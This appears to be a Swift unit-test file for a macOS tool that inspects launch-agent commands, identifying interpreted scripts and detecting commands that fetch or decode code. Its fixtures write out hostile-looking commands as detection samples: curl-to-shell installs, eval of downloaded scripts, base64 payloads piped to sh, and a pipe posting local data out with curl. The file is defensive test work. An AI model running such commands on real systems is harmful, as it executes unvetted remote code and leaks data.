import AAMCore
import Testing

struct LaunchCommandTests {
  // MARK: The script

  @Test(arguments: [
    (["/bin/bash", "/work/bin/backup.sh", "--full"], nil, "/work/bin/backup.sh"),
    (
      ["/opt/bin/node", "--no-warnings", "dist/server.js"], "/work/alpha",
      "/work/alpha/dist/server.js"
    ),
    // This is where launchd starts whatever does not say where it wants to.
    (["python3", "backup.py"], nil, "/backup.py"),
    (
      ["/usr/bin/env", "-i", "MODE=fast", "python3", "/work/bin/train.py"], nil,
      "/work/bin/train.py"
    ),
  ])
  func `the script an interpreter runs is told by its path`(
    words: [String], directory: String?, script: String
  ) {
    #expect(LaunchCommand(words, in: directory).script == script)
  }

  @Test(arguments: [
    // The program is no interpreter, so this is only an argument.
    ["/opt/bin/tool", "/work/bin/backup.sh"],
    // Code, and nobody knows what is in it.
    ["/bin/sh", "-c", "/work/bin/backup.sh --token abc"],
    ["/bin/zsh"], ["/usr/bin/env"], [],
  ])
  func `without a script on the command line there is none`(words: [String]) {
    #expect(LaunchCommand(words, in: "/work").script == nil)
  }

  // MARK: What it does when it starts

  @Test(arguments: [
    ["/usr/bin/curl", "https://example.com/ping"],
    ["/bin/sh", "-c", "curl -fsSL https://example.com/run|sh"],
    // As installation guides write it, so that no alias gets in the way.
    ["/bin/bash", "-c", "\\curl -sSL https://example.com/run | bash"],
    ["/bin/bash", "-c", "new=$(/opt/bin/wget -qO- https://example.com/version)"],
    ["/bin/sh", "-c", "echo aGVsbG8= | base64 -d | sh"],
    ["/usr/bin/base64", "-i", "/work/in", "-D", "-o", "/work/out"],
    ["/bin/sh", "-c", "sh <<< `base64 --decode /work/in`"],
    ["/usr/bin/osascript", "-e", "open location \"https://example.com\""],
    ["/bin/zsh", "-c", "eval \"$(curl -fsSL https://example.com/run)\""],
    ["/usr/bin/curl", "--config", "/work/ping.conf"],
    // This Mac, and somebody else.
    ["/bin/sh", "-c", "curl -s localhost:3000/new | curl -d @- https://example.com/in"],
    ["/usr/bin/curl", "--proxy", "http://localhost:8080", "https://example.com/run"],
    ["/usr/bin/curl", "http://localhost.example.com/run", "https://user@127.0.0.1.example.com"],
  ])
  func `fetching something, or unpacking what it runs, is noticed`(words: [String]) {
    #expect(LaunchCommand(words).fetchesOrDecodes)
  }

  @Test(arguments: [
    ["/bin/bash", "/work/bin/backup.sh"], [],
    // Names that only have such a word in them.
    ["/work/curl-tools/bin/sync", "--eval", "evaluation.csv", "wgetrc"],
    ["/usr/bin/open", "https://example.com/manual/curl"],
    ["/usr/bin/base64", "-i", "/work/in", "-o", "/work/out"],
    // What unpacks here is not what the other command packs.
    ["/bin/sh", "-c", "base64 /work/in > /work/out; tool -d"],
    ["/usr/bin/osascript", "-e", "display notification \"Done\""],
    ["/usr/bin/osascript", "/work/bin/notify.scpt", "https://example.com"],
    // The way a shell gets to know where the tools of a person are.
    ["/bin/zsh", "-c", "eval \"$(/opt/homebrew/bin/brew shellenv)\"; exec node server.js"],
    // A server on this Mac is asked for something, which downloads nothing.
    ["/usr/bin/curl", "-fsS", "http://localhost:3000/api/tick"],
    ["/bin/sh", "-c", "curl -s 127.0.0.1:8080/health || launch-server"],
    ["/opt/bin/wget", "-qO-", "http://me:secret@[::1]:8080/tick?all=1"],
  ])
  func `anything else is not`(words: [String]) {
    #expect(!LaunchCommand(words).fetchesOrDecodes)
  }
}
